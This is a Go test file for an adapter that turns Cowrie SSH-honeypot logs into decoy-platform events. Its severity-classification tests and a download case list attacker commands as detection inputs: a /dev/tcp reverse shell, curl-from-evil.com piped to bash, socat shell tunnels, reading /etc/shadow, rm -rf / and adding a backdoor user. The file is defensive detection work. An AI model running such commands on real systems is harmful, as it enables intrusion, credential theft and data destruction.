package cowrie

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"os"
	"path/filepath"
	"testing"
	"time"

	"github.com/cicdecoy/adapters/pkg/adapter"
	"github.com/cicdecoy/adapters/pkg/checkpoint"
	"github.com/cicdecoy/adapters/pkg/schema"
)

func newTestAdapter() *CowrieAdapter {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	return New(DefaultConfig(), adapter.Config{
		DecoyName:     "test-bastion-01",
		DecoyTier:     3,
		SessionPrefix: "cowrie",
	}, logger)
}

// ── translate tests ──────────────────────────────────────

func TestTranslate_SessionConnect(t *testing.T) {
	a := newTestAdapter()

	raw := `{"eventid":"cowrie.session.connect","timestamp":"2024-01-18T14:03:22.847123Z","session":"abc123","src_ip":"10.0.0.5","src_port":44312,"dst_ip":"192.168.1.10","dst_port":22,"sensor":"honeypot-01","message":"New connection"}`

	event, err := a.translate([]byte(raw))
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if event == nil {
		t.Fatal("expected event, got nil")
	}

	if event.EventType != "connection" {
		t.Errorf("EventType = %q, want %q", event.EventType, "connection")
	}
	if event.Severity != "info" {
		t.Errorf("Severity = %q, want %q", event.Severity, "info")
	}
	if event.SourceIP != "10.0.0.5" {
		t.Errorf("SourceIP = %q, want %q", event.SourceIP, "10.0.0.5")
	}
	if event.SourcePort != 44312 {
		t.Errorf("SourcePort = %d, want %d", event.SourcePort, 44312)
	}
	if event.SessionID != "cowrie-abc123" {
		t.Errorf("SessionID = %q, want %q", event.SessionID, "cowrie-abc123")
	}
	if event.Source.Decoy != "test-bastion-01" {
		t.Errorf("Source.Decoy = %q, want %q", event.Source.Decoy, "test-bastion-01")
	}
	if event.Source.Tier != 3 {
		t.Errorf("Source.Tier = %d, want %d", event.Source.Tier, 3)
	}
	if event.Adapter.OriginalEventID != "cowrie.session.connect" {
		t.Errorf("Adapter.OriginalEventID = %q, want %q", event.Adapter.OriginalEventID, "cowrie.session.connect")
	}
	if event.Data["protocol"] != "ssh" {
		t.Errorf("Data[protocol] = %v, want %q", event.Data["protocol"], "ssh")
	}
	if event.Timestamp.Year() != 2024 {
		t.Errorf("Timestamp year = %d, want 2024", event.Timestamp.Year())
	}
}

func TestTranslate_EventTypes(t *testing.T) {
	a := newTestAdapter()

	tests := []struct {
		name         string
		input        cowrieEvent
		wantType     string
		wantSeverity string
		wantNil      bool
		checkData    map[string]any
	}{
		{
			name: "login_success",
			input: cowrieEvent{
				EventID:  "cowrie.login.success",
				Session:  "s1",
				Src_IP:   "10.0.0.1",
				Username: "root",
				Password: "toor",
			},
			wantType:     "auth.attempt",
			wantSeverity: "medium",
			checkData: map[string]any{
				"accepted": true,
				"username": "root",
				"password": "toor",
				"method":   "password",
			},
		},
		{
			name: "login_failed",
			input: cowrieEvent{
				EventID:  "cowrie.login.failed",
				Session:  "s2",
				Src_IP:   "10.0.0.2",
				Username: "admin",
				Password: "admin123",
			},
			wantType:     "auth.attempt",
			wantSeverity: "info",
			checkData: map[string]any{
				"accepted": false,
				"username": "admin",
				"password": "admin123",
			},
		},
		{
			name: "command_input",
			input: cowrieEvent{
				EventID:  "cowrie.command.input",
				Session:  "s3",
				Src_IP:   "10.0.0.3",
				Input:    "ls -la",
				Username: "root",
			},
			wantType:     "command.exec",
			wantSeverity: "medium", // ls -la is a recon indicator
			checkData: map[string]any{
				"command":  "ls -la",
				"username": "root",
			},
		},
		{
			name: "command_failed",
			input: cowrieEvent{
				EventID: "cowrie.command.failed",
				Session: "s4",
				Input:   "apt-get install nmap",
			},
			wantType:     "command.exec",
			wantSeverity: "info",
			checkData: map[string]any{
				"failed": true,
			},
		},
		{
			name: "file_download",
			input: cowrieEvent{
				EventID:  "cowrie.session.file_download",
				Session:  "s5",
				URL:      "http://evil.com/malware.sh",
				DestFile: "/tmp/malware.sh",
				Shasum:   "abc123def456",
			},
			wantType:     "file.access",
			wantSeverity: "high",
			checkData: map[string]any{
				"access_type": "download",
				"url":         "http://evil.com/malware.sh",
				"sha256":      "abc123def456",
			},
		},
		{
			name: "file_upload",
			input: cowrieEvent{
				EventID: "cowrie.session.file_upload",
				Session: "s6",
				Outfile: "/tmp/payload.bin",
				Shasum:  "deadbeef",
			},
			wantType:     "file.access",
			wantSeverity: "high",
			checkData: map[string]any{
				"access_type": "upload",
				"sha256":      "deadbeef",
			},
		},
		{
			name: "session_closed",
			input: cowrieEvent{
				EventID: "cowrie.session.closed",
				Session: "s7",
				Message: "Connection lost",
			},
			wantType:     "session.closed",
			wantSeverity: "info",
			checkData: map[string]any{
				"message": "Connection lost",
			},
		},
		{
			name: "client_version",
			input: cowrieEvent{
				EventID:  "cowrie.client.version",
				Session:  "s8",
				Version:  "SSH-2.0-OpenSSH_8.9",
				HasshHex: "abc123",
			},
			wantType:     "connection",
			wantSeverity: "info",
			checkData: map[string]any{
				"ssh_client_version": "SSH-2.0-OpenSSH_8.9",
				"hassh":              "abc123",
			},
		},
		{
			name: "client_kex",
			input: cowrieEvent{
				EventID:  "cowrie.client.kex",
				Session:  "s9",
				KexAlgs:  "curve25519-sha256",
				EncCS:    "aes256-ctr",
				MacCS:    "hmac-sha2-256",
				CompCS:   "none",
				HasshHex: "def456",
			},
			wantType:     "connection",
			wantSeverity: "info",
			checkData: map[string]any{
				"kex_algorithms":     "curve25519-sha256",
				"encryption_cs":      "aes256-ctr",
				"mac_cs":             "hmac-sha2-256",
				"compression_cs":     "none",
				"hassh":              "def456",
				"crypto_negotiation": true,
			},
		},
		{
			name: "direct_tcpip_request",
			input: cowrieEvent{
				EventID:  "cowrie.direct-tcpip.request",
				Session:  "s10",
				Src_IP:   "10.0.0.5",
				DestHost: "192.168.1.100",
				DestPort: 3306,
			},
			wantType:     "connection",
			wantSeverity: "high",
			checkData: map[string]any{
				"tunnel_type": "direct-tcpip",
				"dst_host":    "192.168.1.100",
				"dst_port":    3306,
				"protocol":    "ssh",
			},
		},
		{
			name: "unknown_event_returns_nil",
			input: cowrieEvent{
				EventID: "cowrie.log.closed",
				Session: "s11",
			},
			wantNil: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			raw, err := json.Marshal(tt.input)
			if err != nil {
				t.Fatalf("marshal input: %v", err)
			}

			event, err := a.translate(raw)
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}

			if tt.wantNil {
				if event != nil {
					t.Fatalf("expected nil event, got %+v", event)
				}
				return
			}

			if event == nil {
				t.Fatal("expected event, got nil")
			}
			if event.EventType != tt.wantType {
				t.Errorf("EventType = %q, want %q", event.EventType, tt.wantType)
			}
			if event.Severity != tt.wantSeverity {
				t.Errorf("Severity = %q, want %q", event.Severity, tt.wantSeverity)
			}
			if event.Adapter.Name != "cowrie" {
				t.Errorf("Adapter.Name = %q, want %q", event.Adapter.Name, "cowrie")
			}
			if event.Version != "1.0" {
				t.Errorf("Version = %q, want %q", event.Version, "1.0")
			}

			for k, want := range tt.checkData {
				got, ok := event.Data[k]
				if !ok {
					t.Errorf("Data[%q] missing", k)
					continue
				}
				if got != want {
					t.Errorf("Data[%q] = %v (%T), want %v (%T)", k, got, got, want, want)
				}
			}
		})
	}
}

// ── Password hash tests ─────────────────────────────────

func TestHashPassword(t *testing.T) {
	// SHA-256 of "toor"
	hash := hashPassword("toor")
	if hash == "" {
		t.Fatal("expected non-empty hash")
	}
	if len(hash) != 64 {
		t.Errorf("hash length = %d, want 64 hex chars", len(hash))
	}

	// Same password should produce the same hash
	hash2 := hashPassword("toor")
	if hash != hash2 {
		t.Error("same password produced different hashes")
	}

	// Different passwords should produce different hashes
	hash3 := hashPassword("root")
	if hash == hash3 {
		t.Error("different passwords produced same hash")
	}

	// Empty password should return empty string
	if got := hashPassword(""); got != "" {
		t.Errorf("hashPassword(\"\") = %q, want empty", got)
	}
}

func TestTranslate_AuthEventsHavePasswordHash(t *testing.T) {
	a := newTestAdapter()

	tests := []struct {
		name    string
		eventID string
	}{
		{"login_success", "cowrie.login.success"},
		{"login_failed", "cowrie.login.failed"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			raw, _ := json.Marshal(cowrieEvent{
				EventID:  tt.eventID,
				Session:  "s1",
				Username: "root",
				Password: "test123",
			})
			event, err := a.translate(raw)
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}
			if event == nil {
				t.Fatal("expected event, got nil")
			}

			pwHash, ok := event.Data["password_hash"]
			if !ok {
				t.Fatal("password_hash missing from auth event data")
			}
			hashStr, ok := pwHash.(string)
			if !ok || hashStr == "" {
				t.Fatal("password_hash should be a non-empty string")
			}
			if len(hashStr) != 64 {
				t.Errorf("password_hash length = %d, want 64", len(hashStr))
			}
		})
	}
}

// ── Edge cases ───────────────────────────────────────────

func TestTranslate_MalformedJSON(t *testing.T) {
	a := newTestAdapter()

	tests := []struct {
		name  string
		input string
	}{
		{"empty_string", ""},
		{"not_json", "this is not json"},
		{"partial_json", `{"eventid": "cowrie.session.connect"`},
		{"array_instead_of_object", `[1, 2, 3]`},
		{"null", "null"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			_, err := a.translate([]byte(tt.input))
			if err == nil && tt.input != "null" {
				// null is valid JSON that unmarshals to zero-value struct, returns nil event
				// (unknown event type), so no error
				t.Error("expected error for malformed input")
			}
		})
	}
}

func TestTranslate_MissingFields(t *testing.T) {
	a := newTestAdapter()

	// Minimal event: only eventid present
	raw := `{"eventid":"cowrie.session.connect"}`
	event, err := a.translate([]byte(raw))
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if event == nil {
		t.Fatal("expected event, got nil")
	}
	if event.EventType != "connection" {
		t.Errorf("EventType = %q, want %q", event.EventType, "connection")
	}
	// SourceIP should be empty string, not panic
	if event.SourceIP != "" {
		t.Errorf("SourceIP = %q, want empty", event.SourceIP)
	}
	// SessionID should still have the prefix
	if event.SessionID != "cowrie-" {
		t.Errorf("SessionID = %q, want %q", event.SessionID, "cowrie-")
	}
}

func TestTranslate_TimestampParsing(t *testing.T) {
	a := newTestAdapter()

	tests := []struct {
		name      string
		timestamp string
		wantYear  int
	}{
		{"valid_timestamp", "2024-06-15T10:30:00.123456Z", 2024},
		{"invalid_timestamp", "not-a-timestamp", 0}, // will keep default (time.Now)
		{"empty_timestamp", "", 0},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			raw, _ := json.Marshal(cowrieEvent{
				EventID:   "cowrie.session.connect",
				Timestamp: tt.timestamp,
				Session:   "s1",
			})
			event, err := a.translate(raw)
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}
			if tt.wantYear > 0 && event.Timestamp.Year() != tt.wantYear {
				t.Errorf("Timestamp.Year = %d, want %d", event.Timestamp.Year(), tt.wantYear)
			}
		})
	}
}

// ── classifyCommandSeverity tests ────────────────────────

func TestClassifyCommandSeverity(t *testing.T) {
	tests := []struct {
		name     string
		command  string
		expected string
	}{
		// Critical severity - active exploitation/exfil
		{"mkfifo", "mkfifo /tmp/backpipe", "critical"},
		{"dev_shm", "echo payload > /dev/shm/x", "critical"},
		{"busybox", "busybox wget http://evil.com/bot", "critical"},
		{"tftp", "tftp -g -r payload 10.0.0.1", "critical"},

		// High severity - post-exploitation
		{"shadow_file", "cat /etc/shadow", "high"},
		{"passwd_file", "cat /etc/passwd", "high"},
		{"ssh_keys", "cat ~/.ssh/authorized_keys", "high"},
		{"wget_download", "wget http://evil.com/payload.sh", "high"},
		{"curl_download", "curl http://evil.com/shell.sh | bash", "high"},
		{"chmod_exec", "chmod +x /tmp/payload", "high"},
		{"netcat", "nc -lvp 4444", "high"},
		{"reverse_shell", "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1", "high"},
		{"base64_decode", "echo c2ggLWkgPiYg | base64 -d | bash", "high"},
		{"python_exec", "python -c 'import os; os.system(\"id\")'", "high"},
		{"perl_exec", "perl -e 'exec \"/bin/sh\"'", "high"},
		{"iptables", "iptables -F", "high"},
		{"clear_history", "history -c", "high"},
		{"rm_rf", "rm -rf /", "high"},
		{"nmap_scan", "nmap -sV 192.168.1.0/24", "high"},
		{"crontab", "crontab -e", "high"},
		{"useradd", "useradd backdoor", "high"},
		{"socat_tunnel", "socat TCP:10.0.0.1:443 EXEC:sh", "high"},

		// Medium severity - reconnaissance
		{"whoami", "whoami", "medium"},
		{"id_command", "id", "medium"},
		{"uname", "uname -a", "medium"},
		{"ifconfig", "ifconfig", "medium"},
		{"ip_addr", "ip addr show", "medium"},
		{"proc_info", "cat /proc/cpuinfo", "medium"},
		{"ps_aux", "ps aux", "medium"},
		{"netstat", "netstat -tulpn", "medium"},
		{"ss_command", "ss -tulpn", "medium"},
		{"ls_la", "ls -la /root", "medium"},
		{"find_root", "find / -name '*.conf'", "medium"},
		{"env_command", "env", "medium"},
		{"printenv", "printenv", "medium"},
		{"hostname", "hostname", "medium"},
		{"df_disk", "df -h", "medium"},
		{"lsof", "lsof -i", "medium"},
		{"dpkg_list", "dpkg -l", "medium"},

		// Info - benign commands
		{"simple_ls", "ls", "info"},
		{"echo_hello", "echo hello", "info"},
		{"pwd", "pwd", "info"},
		{"date", "date", "info"},
		{"empty_command", "", "info"},

		// Case insensitive
		{"uppercase_wget", "WGET http://evil.com/payload", "high"},
		{"mixed_case_whoami", "WHOAMI", "medium"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := classifyCommandSeverity(tt.command)
			if got != tt.expected {
				t.Errorf("classifyCommandSeverity(%q) = %q, want %q", tt.command, got, tt.expected)
			}
		})
	}
}

// ── Constructor and config tests ─────────────────────────

func TestNew_DefaultSessionPrefix(t *testing.T) {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(DefaultConfig(), adapter.Config{
		DecoyName: "test",
		DecoyTier: 1,
	}, logger)

	if a.common.SessionPrefix != "cowrie" {
		t.Errorf("SessionPrefix = %q, want %q", a.common.SessionPrefix, "cowrie")
	}
}

func TestNew_CustomSessionPrefix(t *testing.T) {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(DefaultConfig(), adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "custom",
	}, logger)

	if a.common.SessionPrefix != "custom" {
		t.Errorf("SessionPrefix = %q, want %q", a.common.SessionPrefix, "custom")
	}
}

func TestDefaultConfig(t *testing.T) {
	cfg := DefaultConfig()
	if cfg.LogPath != "/var/log/cowrie/cowrie.json" {
		t.Errorf("LogPath = %q, want %q", cfg.LogPath, "/var/log/cowrie/cowrie.json")
	}
}

func TestName(t *testing.T) {
	a := newTestAdapter()
	if a.Name() != "cowrie" {
		t.Errorf("Name() = %q, want %q", a.Name(), "cowrie")
	}
}

func TestHealthCheck_NonexistentFile(t *testing.T) {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{LogPath: "/nonexistent/path/cowrie.json"}, adapter.Config{
		DecoyName: "test",
		DecoyTier: 1,
	}, logger)

	err := a.HealthCheck(context.Background())
	if err == nil {
		t.Error("expected error for nonexistent file")
	}
	if !os.IsNotExist(err) {
		t.Errorf("expected not-exist error, got: %v", err)
	}
}

// ── truncate helper ──────────────────────────────────────

func TestTruncate(t *testing.T) {
	tests := []struct {
		name     string
		input    string
		n        int
		expected string
	}{
		{"short_string", "hello", 10, "hello"},
		{"exact_length", "hello", 5, "hello"},
		{"truncated", "hello world", 5, "hello..."},
		{"empty", "", 5, ""},
		{"zero_n", "hello", 0, "..."},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := truncate(tt.input, tt.n)
			if got != tt.expected {
				t.Errorf("truncate(%q, %d) = %q, want %q", tt.input, tt.n, got, tt.expected)
			}
		})
	}
}

// ── NATS subject integration ─────────────────────────────

func TestTranslate_NATSSubject(t *testing.T) {
	a := newTestAdapter()

	tests := []struct {
		name        string
		eventID     string
		wantSubject string
	}{
		{"connection", "cowrie.session.connect", "cicdecoy.decoy.events.test-bastion-01.connection"},
		{"auth_attempt", "cowrie.login.success", "cicdecoy.decoy.events.test-bastion-01.auth.attempt"},
		{"command_exec", "cowrie.command.input", "cicdecoy.decoy.events.test-bastion-01.command.exec"},
		{"file_access", "cowrie.session.file_download", "cicdecoy.decoy.events.test-bastion-01.file.access"},
		{"session_closed", "cowrie.session.closed", "cicdecoy.decoy.events.test-bastion-01.session.closed"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			raw, _ := json.Marshal(cowrieEvent{
				EventID: tt.eventID,
				Session: "s1",
			})
			event, err := a.translate(raw)
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}
			if event == nil {
				t.Fatal("expected event, got nil")
			}
			got := event.NATSSubject()
			if got != tt.wantSubject {
				t.Errorf("NATSSubject() = %q, want %q", got, tt.wantSubject)
			}
		})
	}
}

// ── Checkpoint tests ─────────────────────────────────────

func TestStart_CheckpointWriteAndResume(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "cowrie.json")
	cpPath := filepath.Join(dir, "cowrie.ckpt")

	// Write some events to the log file.
	line1 := `{"eventid":"cowrie.session.connect","session":"s1","src_ip":"10.0.0.1","src_port":1234,"dst_ip":"192.168.1.1","dst_port":22}` + "\n"
	line2 := `{"eventid":"cowrie.login.success","session":"s1","src_ip":"10.0.0.1","username":"root","password":"toor"}` + "\n"
	if err := os.WriteFile(logPath, []byte(line1+line2), 0644); err != nil {
		t.Fatal(err)
	}

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:        logPath,
		CheckpointPath: cpPath,
		Backfill:       true, // process from beginning
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "cowrie",
	}, logger)

	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)

	done := make(chan struct{})
	go func() {
		_ = a.Start(ctx, events)
		close(done)
	}()

	// Collect events.
	var received []schema.Event
	timeout := time.After(2 * time.Second)
	for i := 0; i < 2; i++ {
		select {
		case e := <-events:
			received = append(received, e)
		case <-timeout:
			t.Fatalf("timed out waiting for events, got %d", len(received))
		}
	}
	cancel()
	<-done

	if len(received) != 2 {
		t.Fatalf("got %d events, want 2", len(received))
	}
	if received[0].EventType != "connection" {
		t.Errorf("event[0].EventType = %q, want %q", received[0].EventType, "connection")
	}
	if received[1].EventType != "auth.attempt" {
		t.Errorf("event[1].EventType = %q, want %q", received[1].EventType, "auth.attempt")
	}

	// Verify checkpoint was written.
	offset, ok, err := checkpoint.Read(cpPath)
	if err != nil {
		t.Fatalf("read checkpoint: %v", err)
	}
	if !ok {
		t.Fatal("expected checkpoint to exist")
	}
	if offset <= 0 {
		t.Errorf("checkpoint offset = %d, want > 0", offset)
	}

	// Now append a third event and restart with checkpoint (not backfill).
	line3 := `{"eventid":"cowrie.session.closed","session":"s1","message":"bye"}` + "\n"
	f, err := os.OpenFile(logPath, os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		t.Fatal(err)
	}
	f.WriteString(line3)
	f.Close()

	a2 := New(Config{
		LogPath:        logPath,
		CheckpointPath: cpPath,
		Backfill:       false, // resume from checkpoint
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "cowrie",
	}, logger)

	events2 := make(chan schema.Event, 10)
	ctx2, cancel2 := context.WithTimeout(context.Background(), 2*time.Second)

	done2 := make(chan struct{})
	go func() {
		_ = a2.Start(ctx2, events2)
		close(done2)
	}()

	// Should only get the third event (resumed past first two).
	select {
	case e := <-events2:
		if e.EventType != "session.closed" {
			t.Errorf("resumed event type = %q, want %q", e.EventType, "session.closed")
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for resumed event")
	}
	cancel2()
	<-done2
}

func TestStart_BackfillMode(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "cowrie.json")

	line := `{"eventid":"cowrie.session.connect","session":"s1","src_ip":"10.0.0.1","src_port":1234,"dst_ip":"192.168.1.1","dst_port":22}` + "\n"
	os.WriteFile(logPath, []byte(line), 0644)

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:  logPath,
		Backfill: true,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "cowrie",
	}, logger)

	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go func() {
		_ = a.Start(ctx, events)
	}()

	select {
	case e := <-events:
		if e.EventType != "connection" {
			t.Errorf("EventType = %q, want %q", e.EventType, "connection")
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out: backfill mode did not read existing events")
	}
	cancel()
}

func TestStart_NoBackfillSkipsExisting(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "cowrie.json")

	// Write an existing event.
	line := `{"eventid":"cowrie.session.connect","session":"s1","src_ip":"10.0.0.1","src_port":1234,"dst_ip":"192.168.1.1","dst_port":22}` + "\n"
	os.WriteFile(logPath, []byte(line), 0644)

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:  logPath,
		Backfill: false, // should seek to end
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "cowrie",
	}, logger)

	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 500*time.Millisecond)
	defer cancel()

	go func() {
		_ = a.Start(ctx, events)
	}()

	// Should NOT receive the existing event.
	select {
	case e := <-events:
		t.Fatalf("unexpected event received: %+v", e)
	case <-ctx.Done():
		// Expected: no events
	}
}

func TestStart_LogRotationDetection(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "cowrie.json")

	// Write initial data.
	line1 := `{"eventid":"cowrie.session.connect","session":"s1","src_ip":"10.0.0.1","src_port":1234,"dst_ip":"192.168.1.1","dst_port":22}` + "\n"
	os.WriteFile(logPath, []byte(line1), 0644)

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:  logPath,
		Backfill: true,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "cowrie",
	}, logger)

	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()

	go func() {
		_ = a.Start(ctx, events)
	}()

	// Read the first event.
	select {
	case <-events:
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for first event")
	}

	// Simulate log rotation: truncate and write new data.
	time.Sleep(200 * time.Millisecond)
	line2 := `{"eventid":"cowrie.login.failed","session":"s2","src_ip":"10.0.0.2","username":"admin","password":"admin"}` + "\n"
	os.WriteFile(logPath, []byte(line2), 0644)

	// Should eventually get the new event from the rotated file.
	select {
	case e := <-events:
		if e.EventType != "auth.attempt" {
			t.Errorf("post-rotation EventType = %q, want %q", e.EventType, "auth.attempt")
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for post-rotation event")
	}
	cancel()
}

// ── Metrics tests ────────────────────────────────────────

func TestMetrics_Counting(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "cowrie.json")

	// Write a known event and an unknown event.
	known := `{"eventid":"cowrie.session.connect","session":"s1","src_ip":"10.0.0.1","src_port":1234,"dst_ip":"192.168.1.1","dst_port":22}` + "\n"
	unknown := `{"eventid":"cowrie.log.internal","session":"s1"}` + "\n"
	os.WriteFile(logPath, []byte(known+unknown), 0644)

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:  logPath,
		Backfill: true,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "cowrie",
	}, logger)

	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go func() {
		_ = a.Start(ctx, events)
	}()

	// Wait for the known event.
	select {
	case <-events:
	case <-time.After(2 * time.Second):
		t.Fatal("timed out")
	}

	// Give the loop time to process the unknown event too.
	time.Sleep(200 * time.Millisecond)
	cancel()

	emitted, skipped, errors, lastEvent := a.Metrics()
	if emitted != 1 {
		t.Errorf("eventsEmitted = %d, want 1", emitted)
	}
	if skipped != 1 {
		t.Errorf("eventsSkipped = %d, want 1", skipped)
	}
	if errors != 0 {
		t.Errorf("errors = %d, want 0", errors)
	}
	if lastEvent.IsZero() {
		t.Error("lastEventTime should be set")
	}
}

func TestMetrics_Errors(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "cowrie.json")

	// Write malformed JSON.
	os.WriteFile(logPath, []byte("not json\n"), 0644)

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:  logPath,
		Backfill: true,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "cowrie",
	}, logger)

	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 1*time.Second)
	defer cancel()

	go func() {
		_ = a.Start(ctx, events)
	}()

	time.Sleep(300 * time.Millisecond)
	cancel()

	_, _, errors, _ := a.Metrics()
	if errors < 1 {
		t.Errorf("errors = %d, want >= 1", errors)
	}
}

// ── Checkpoint edge cases ────────────────────────────────

func TestSeekToStart_CheckpointExceedsFileSize(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "cowrie.json")
	cpPath := filepath.Join(dir, "cowrie.ckpt")

	// Write a small file but set a large checkpoint offset.
	os.WriteFile(logPath, []byte(`{"eventid":"cowrie.session.connect","session":"s1"}`+"\n"), 0644)
	checkpoint.Write(cpPath, 999999)

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:        logPath,
		CheckpointPath: cpPath,
		Backfill:       false,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "cowrie",
	}, logger)

	// Should fall back to beginning (not error), and read the event.
	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)

	done := make(chan struct{})
	go func() {
		_ = a.Start(ctx, events)
		close(done)
	}()

	select {
	case e := <-events:
		if e.EventType != "connection" {
			t.Errorf("EventType = %q, want %q", e.EventType, "connection")
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out: should have read from beginning after oversized checkpoint")
	}
	cancel()
	<-done
}

// ── Direct-tcpip test with NATS subject ──────────────────

func TestTranslate_DirectTcpipNATSSubject(t *testing.T) {
	a := newTestAdapter()
	raw, _ := json.Marshal(cowrieEvent{
		EventID:  "cowrie.direct-tcpip.request",
		Session:  "s1",
		Src_IP:   "10.0.0.5",
		DestHost: "internal.host",
		DestPort: 3306,
	})
	event, err := a.translate(raw)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if event == nil {
		t.Fatal("expected event, got nil")
	}
	want := "cicdecoy.decoy.events.test-bastion-01.connection"
	if got := event.NATSSubject(); got != want {
		t.Errorf("NATSSubject() = %q, want %q", got, want)
	}
}

// ── Large buffer test ────────────────────────────────────

func TestStart_LargeJSONLine(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "cowrie.json")

	// Create a command input event with a very long command (> default 64KB scanner limit).
	longCmd := ""
	for i := 0; i < 100000; i++ {
		longCmd += "A"
	}
	line := fmt.Sprintf(`{"eventid":"cowrie.command.input","session":"s1","src_ip":"10.0.0.1","input":"%s","username":"root"}`, longCmd) + "\n"
	os.WriteFile(logPath, []byte(line), 0644)

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:  logPath,
		Backfill: true,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "cowrie",
	}, logger)

	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go func() {
		_ = a.Start(ctx, events)
	}()

	select {
	case e := <-events:
		if e.EventType != "command.exec" {
			t.Errorf("EventType = %q, want %q", e.EventType, "command.exec")
		}
		cmd, ok := e.Data["command"].(string)
		if !ok || len(cmd) != 100000 {
			t.Errorf("command length = %d, want 100000", len(cmd))
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out: 1MB buffer should handle large lines")
	}
	cancel()
}
